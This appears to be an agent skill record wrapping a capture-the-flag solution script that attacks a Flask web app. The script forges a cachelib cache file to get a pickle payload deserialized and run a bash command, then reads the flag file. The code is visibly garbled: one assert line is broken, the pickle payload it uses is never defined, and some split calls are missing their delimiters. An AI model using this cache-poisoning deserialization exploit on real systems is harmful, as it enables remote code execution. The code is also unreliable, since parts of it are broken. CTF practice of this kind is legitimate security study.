---
id: script-solution-b04bbb
name: solution (a291da)
description: ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L222-L224
category: web
triggers: [solution, web_exploitation, flask]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-ba368f36b903
source_type: script
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solution

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-ba368f36b903.json` (`TECH-6CCD02D0CA5AD8AF`)
**Source validation:** `imported`

## When to use

- solution
- web_exploitation
- Flask

## Steps

### 1. Review the documented script

ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L222-L224

**Expected:** The script's inputs and assumptions match the target.

### 2. solution

Run the documented solution script with challenge-specific values.

```python
import os
import struct
import time
import hashlib
import urllib.parse
import httpx

HOST = os.getenv("HOST", "localhost")
PORT = int(os.getenv("PORT", 3000))

shell_payload = """
bash -c "od /f*>*/*/*"
""".strip()
assert len(shell_payload)  time.time()

client = httpx.Client(base_url=f"http://{HOST}:{PORT}")

res = client.post(
    "/new",
    data={
        "title": "x",
        "content": "test",
    },
)
assert res.status_code == 302
result_path = res.headers["Location"]

res = client.post(
    "/new",
    data={
        "title": "/app/e",
        "content": shell_payload,
    },
)
assert res.status_code == 302

req_path = "/00000000-0000-0000-0000-000000000000/x"

# ref. https://github.com/pallets-eco/flask-caching/blob/v.2.3.0/src/flask_caching/__init__.py#L458-L497
cache_hash = str(hashlib.md5(str(tuple()).encode()).hexdigest())
cache_key = req_path + cache_hash

# ref. https://github.com/pallets-eco/cachelib/blob/0.13.0/src/cachelib/file.py#L210-L216
file_name = hashlib.md5(cache_key.encode()).hexdigest()
print(f"{file_name = }")

res = client.post(
    "/new",
    content=f"title=/tmp/cache/{file_name}&content={urllib.parse.quote(pickle_payload)}",
    headers={
        "Content-Type": "application/x-www-form-urlencoded",
    },
)
assert res.status_code == 302

res = client.get(req_path)
assert res.status_code == 500

res = client.get(result_path)
content = res.text.split("")[1].split("")[0]
print(f"{content = }")

flag = b""
for line in content.splitlines():
    for part in line.strip()[8:].split(" "):
        if not part:
            continue
        flag += int(part, base=8).to_bytes(2, "little")
print(flag.decode())
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`HOST`, `PORT`, `L458`, `L497`, `L210`, `L216`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
